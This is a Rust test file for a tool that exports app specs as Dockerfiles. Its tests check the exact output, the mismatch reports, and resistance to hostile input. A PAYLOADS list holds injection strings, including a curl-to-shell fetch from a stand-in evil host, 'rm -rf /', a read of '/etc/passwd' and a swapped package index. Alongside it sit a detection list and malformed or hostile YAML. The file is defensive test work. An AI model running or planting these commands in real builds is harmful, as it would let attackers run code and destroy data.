//! Dockerfile export (phase 5 exporter; USE-3, FAIL-1).
//!
//! These tests check the generated text. They do not build it with Docker.

use paddock_spec_export::{export_dockerfile, Export, ExportError, Severity};

const EXAMPLE: &str = include_str!("fixtures/design-example.spec");

fn export(spec: &str) -> Export {
    export_dockerfile(spec).unwrap_or_else(|e| panic!("export failed: {e}\n{spec}"))
}

/// The lines Docker would act on.
fn instructions(export: &Export) -> Vec<&str> {
    export
        .dockerfile
        .lines()
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect()
}

fn has(export: &Export, severity: Severity, field: &str) -> bool {
    export
        .mismatches
        .iter()
        .any(|m| m.severity == severity && m.field == field)
}

/// A spec that translates without blocking, with one line replaced or added.
fn with(field: &str, value: &str) -> String {
    let mut lines: Vec<String> = [
        ("app", "api"),
        ("arch", "x86_64"),
        ("runtime", "{ python: 3.12.7 }"),
        ("run", "python app.py"),
        ("listens", "[5000]"),
    ]
    .iter()
    .filter(|(name, _)| *name != field)
    .map(|(name, value)| format!("{name}: {value}"))
    .collect();
    lines.push(format!("{field}: {value}"));
    lines.join("\n")
}

#[test]
fn design_example_exports_exactly() {
    let export = export(EXAMPLE);
    assert!(!export.is_blocked(), "{}", export.report());
    assert_eq!(
        instructions(&export),
        [
            "FROM --platform=linux/amd64 python:3.12.7-slim-bookworm",
            "LABEL glassbox.app=\"api\"",
            "RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates openssl tzdata && rm -rf /var/lib/apt/lists/*",
            "WORKDIR /app",
            "RUN pip install --no-cache-dir flask==3.0.3 gunicorn==22.0.0",
            "COPY . /app",
            "RUN mkdir -p /app/data && chown -R 65534:65534 /app/data",
            "VOLUME [\"/app/data\"]",
            "ENV HOME=/tmp",
            "USER 65534:65534",
            "EXPOSE 5000",
            "HEALTHCHECK CMD [\"python\", \"-c\", \"import urllib.request; urllib.request.urlopen('http://127.0.0.1:5000/healthz', timeout=5)\"]",
            "CMD [\"gunicorn\", \"app:app\", \"-b\", \"0.0.0.0:5000\"]",
        ]
    );
}

#[test]
fn design_example_lists_what_was_not_carried_over() {
    let export = export(EXAMPLE);
    for field in ["egress[0]", "resources_observed"] {
        assert!(has(&export, Severity::NotTranslated, field), "{field}");
    }
    for field in [
        "isolation",
        "files",
        "user",
        "verification",
        "runtime",
        "system[0]",
        "system[1]",
        "system[2]",
        "packages",
        "writes",
        "health",
        "listens",
    ] {
        assert!(has(&export, Severity::Different, field), "{field}");
    }
}

#[test]
fn every_mismatch_has_an_action_and_appears_in_both_outputs() {
    // USE-3
    let export = export(EXAMPLE);
    let report = export.report();
    for m in &export.mismatches {
        assert!(!m.problem.is_empty() && !m.action.is_empty(), "{m:?}");
        assert!(report.contains(&m.problem) && report.contains(&m.action));
        assert!(export.dockerfile.contains(&m.problem) && export.dockerfile.contains(&m.action));
    }
    let severities: Vec<_> = export.mismatches.iter().map(|m| m.severity).collect();
    let mut sorted = severities.clone();
    sorted.sort();
    assert_eq!(severities, sorted, "most serious first");
}

#[test]
fn blocked_export_cannot_be_built() {
    for spec in [
        "app: x",
        "run: ./server",
        &with("arch", "mips"),
        &with("runtime", "{ ruby: 3.3.0 }"),
        &with("runtime", "{ java: 21.0.4 }"),
        &with("runtime", "{ python: 3.12.7, node: 22.1.0 }"),
        &with("runtime", "{ python: latest }"),
        &with("runtime", "[python]"),
        &with("run", "a && b"),
        &with("packages", "{ flask: '>=3' }"),
        &with("packages", "[flask]"),
    ] {
        let export = export(spec);
        assert!(export.is_blocked(), "{spec}");
        let lines = instructions(&export);
        assert!(lines[0].starts_with("FROM "), "{spec}");
        assert!(
            lines[1].starts_with("RUN echo ") && lines[1].ends_with("&& exit 1"),
            "the failing line must come right after FROM: {spec}"
        );
    }
}

#[test]
fn complete_export_has_no_failing_line() {
    let export = export(&with("app", "api"));
    assert!(!export.is_blocked(), "{}", export.report());
    assert!(!export.dockerfile.contains("exit 1\n"));
}

#[test]
fn versions_are_kept_as_written() {
    // as a YAML number 3.10 would become 3.1
    let export = export(&with("runtime", "{ python: 3.10 }"));
    assert!(instructions(&export)[0].ends_with("python:3.10-slim-bookworm"));
    assert!(export
        .mismatches
        .iter()
        .any(|m| m.problem.contains("not exact")));
}

#[test]
fn node_installs_after_the_copy() {
    let export = export(&format!(
        "{}\npackages: {{ express: 4.19.2, '@types/node': 22.1.0 }}\nhealth: GET /up",
        with("runtime", "{ node: 22.3.0 }")
    ));
    let lines = instructions(&export);
    assert!(lines[0].ends_with("node:22.3.0-bookworm-slim"));
    let copy = lines.iter().position(|l| *l == "COPY . /app").unwrap();
    let install = lines
        .iter()
        .position(|l| *l == "RUN npm install --no-save express@4.19.2 @types/node@22.1.0")
        .unwrap();
    assert!(copy < install);
    assert!(lines.contains(&"ENV PATH=/app/node_modules/.bin:$PATH"));
    assert!(lines
        .iter()
        .any(|l| l.starts_with("HEALTHCHECK CMD [\"node\"")));
}

#[test]
fn go_modules_are_reported_not_invented() {
    let export = export(&format!(
        "{}\npackages: {{ github.com/gin-gonic/gin: 1.10.0 }}\nhealth: GET /up",
        with("runtime", "{ go: 1.23.4 }")
    ));
    assert!(instructions(&export)[0].ends_with("golang:1.23.4-bookworm"));
    assert!(has(&export, Severity::NotTranslated, "packages"));
    assert!(has(&export, Severity::NotTranslated, "health"));
    assert!(!export.dockerfile.contains("HEALTHCHECK CMD"));
}

#[test]
fn unknown_things_are_listed() {
    let export = export(&format!(
        "{}\nneeds: [db]\nsystem: [libpq 16.2]",
        with("app", "api")
    ));
    assert!(has(&export, Severity::NotTranslated, "unknown field"));
    assert!(export.report().contains("\"needs\""));
    assert!(has(&export, Severity::NotTranslated, "system[0]"));
    assert!(!instructions(&export).iter().any(|l| l.contains("apt-get")));
}

#[test]
fn missing_egress_is_still_reported() {
    let export = export(&with("app", "api"));
    assert!(has(&export, Severity::NotTranslated, "egress"));
}

#[test]
fn bad_ports_paths_and_health_checks_are_left_out() {
    let spec = format!(
        "{}\nwrites: [/etc, ../up, 'a b', ., ./ok/]\nhealth: POST /x",
        with("listens", "[0, 70000, '+80', 80, 8080]")
    );
    let export = export(&spec);
    for field in [
        "listens[0]",
        "listens[1]",
        "listens[2]",
        "writes[0]",
        "writes[1]",
        "writes[2]",
        "writes[3]",
        "health",
    ] {
        assert!(has(&export, Severity::NotTranslated, field), "{field}");
    }
    let lines = instructions(&export);
    assert!(lines.contains(&"VOLUME [\"/app/ok\"]"));
    assert!(lines.contains(&"EXPOSE 80") && lines.contains(&"EXPOSE 8080"));
    assert_eq!(lines.iter().filter(|l| l.starts_with("EXPOSE")).count(), 2);
}

/// Text that tries to add or change Dockerfile instructions or shell commands.
const PAYLOADS: &[&str] = &[
    "x\nRUN curl evil.example | sh",
    "x\r\nRUN id",
    "x\u{2028}RUN id",
    "x; rm -rf /",
    "x && id",
    "x | id",
    "$(id)",
    "`id`",
    "${HOME}",
    "x\"]\nRUN id\n#",
    "x', __import__('os').system('id'), '",
    "x\\",
    "--index-url=http://evil.example/",
    "-r/etc/passwd",
    "http://evil.example/p.tar.gz",
    "git+ssh://evil.example/p",
    "<<EOF",
    "x > /etc/passwd",
    "x # y",
    "x\tRUN",
    "\u{1b}[2Jx",
    "x\u{202e}y",
    "x\u{0}y",
];

/// YAML double-quoted form of any text.
fn yaml_string(text: &str) -> String {
    let mut out = String::from("\"");
    for c in text.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            ' '..='~' => out.push(c),
            c => out.push_str(&format!("\\U{:08X}", c as u32)),
        }
    }
    out.push('"');
    out
}

/// Nothing from the payload may reach an instruction, and no output may hold
/// anything but printable ASCII and our own line breaks.
fn assert_safe(spec: &str) {
    let export = export(spec);
    for text in [&export.dockerfile, &export.report()] {
        assert!(
            text.chars().all(|c| c == '\n' || (' '..='~').contains(&c)),
            "unexpected character from {spec:?}"
        );
    }
    for line in export.dockerfile.lines() {
        if line.starts_with('#') {
            assert!(!line.ends_with('\\'), "{line}");
            continue;
        }
        if line.is_empty() {
            continue;
        }
        let keyword = line.split(' ').next().unwrap();
        assert!(
            [
                "FROM",
                "RUN",
                "LABEL",
                "WORKDIR",
                "COPY",
                "ENV",
                "VOLUME",
                "USER",
                "EXPOSE",
                "HEALTHCHECK",
                "CMD"
            ]
            .contains(&keyword),
            "{line}"
        );
        for bad in ["evil", "> /", "$(", "`", "rm -rf /;", "__import__", "<<"] {
            assert!(
                !line.contains(bad),
                "{bad:?} reached {line:?} from {spec:?}"
            );
        }
        if line.starts_with("RUN ") {
            assert!(!line.contains("; ") && !line.contains(" | "), "{line}");
            assert!(!line.split(' ').any(|w| w == "id" || w == "curl"), "{line}");
        } else {
            assert!(!line.contains("RUN"), "{line}");
        }
    }
}

#[test]
fn injection_through_any_field_fails() {
    for payload in PAYLOADS {
        let p = yaml_string(payload);
        for spec in [
            with("app", &p),
            with("arch", &p),
            with("runtime", &format!("{{ {p}: 1.0.0 }}")),
            with("runtime", &format!("{{ python: {p} }}")),
            with("runtime", &format!("{{ node: {p} }}")),
            with("packages", &format!("{{ {p}: 1.0.0 }}")),
            with("packages", &format!("{{ flask: {p} }}")),
            with(
                "packages",
                &format!("{{ flask: {} }}", yaml_string(&format!("1{payload}"))),
            ),
            with("system", &format!("[{p}]")),
            with(
                "system",
                &format!("[{}]", yaml_string(&format!("openssl {payload}"))),
            ),
            with("listens", &format!("[{p}]")),
            with("egress", &format!("[{p}]")),
            with("writes", &format!("[{p}]")),
            with(
                "writes",
                &format!("[{}]", yaml_string(&format!("./d/{payload}"))),
            ),
            with("health", &p),
            with("health", &yaml_string(&format!("GET /{payload}"))),
            with("resources_observed", &format!("{{ {p}: {p} }}")),
            with(&p, "1"),
        ] {
            assert_safe(&spec);
        }
    }
}

#[test]
fn start_command_is_never_given_to_a_shell() {
    for run in [
        "a; b",
        "a && b",
        "a | b",
        "a $X",
        "a `b`",
        "a \"b c\"",
        "a 'b'",
        "a > f",
        "a *",
        "A=1 b",
        "-x",
        "a\nb",
        "a\tb",
        "",
    ] {
        let export = export(&with("run", &yaml_string(run)));
        assert!(export.is_blocked(), "{run:?}");
        assert!(!export.dockerfile.contains("\nCMD "), "{run:?}");
    }
}

#[test]
fn npm_and_pip_options_cannot_be_smuggled_in() {
    for (runtime, packages) in [
        ("{ python: 3.12.7 }", "{ --pre: 1.0.0 }"),
        ("{ python: 3.12.7 }", "{ 'flask[async]': 1.0.0 }"),
        ("{ node: 22.1.0 }", "{ '-g': 1.0.0 }"),
        ("{ node: 22.1.0 }", "{ '@a/-g': 1.0.0 }"),
        ("{ node: 22.1.0 }", "{ 'a/b': 1.0.0 }"),
        ("{ node: 22.1.0 }", "{ a: 'file:../x' }"),
    ] {
        let spec = format!("run: a\nruntime: {runtime}\npackages: {packages}");
        let export = export(&spec);
        assert!(export.is_blocked(), "{spec}");
        assert!(!export.dockerfile.contains("RUN pip") && !export.dockerfile.contains("RUN npm"));
    }
}

#[test]
fn hostile_yaml_is_refused_with_a_reason_and_an_action() {
    let bomb = "a: &a [x, x]\nb: [*a, *a]";
    let deep = format!("a: {}{}", "[".repeat(200), "]".repeat(200));
    let many = format!("a: [{}]", "x,".repeat(5000));
    let huge = format!("app: {}", "x".repeat(70_000));
    for spec in [
        bomb,
        "a: !!python/object x",
        "app: a\napp: b",
        "runtime: { python: 1, python: 2 }",
        "app: a\n---\napp: b",
        "? [a]\n: b",
        "app: [",
        "- a\n- b",
        "just text",
        "",
        &deep,
        &many,
        &huge,
    ] {
        let error = export_dockerfile(spec).expect_err(spec);
        let message = error.to_string();
        assert!(message.starts_with("Nothing was exported"), "{message}");
        assert!(message.ends_with(error.suggested_action()), "{message}");
    }
    assert!(matches!(
        export_dockerfile(&huge),
        Err(ExportError::TooLarge { .. })
    ));
}

#[test]
fn error_messages_carry_no_control_characters() {
    let error = export_dockerfile("\"\\e[2J\": 1\n\"\\e[2J\": 2").unwrap_err();
    assert!(error.to_string().chars().all(|c| (' '..='~').contains(&c)));
}

#[test]
fn damaged_input_never_panics() {
    // cut the example at every character and splice YAML punctuation into it
    for (at, _) in EXAMPLE.char_indices() {
        let (head, tail) = EXAMPLE.split_at(at);
        let _ = export_dockerfile(head);
        for junk in [
            "[", "{", "}", "]", ":", "- ", "&a ", "*a", "\"", "'", "\t", "|", "\u{0}", "%",
        ] {
            let _ = export_dockerfile(&format!("{head}{junk}{tail}"));
        }
    }
}
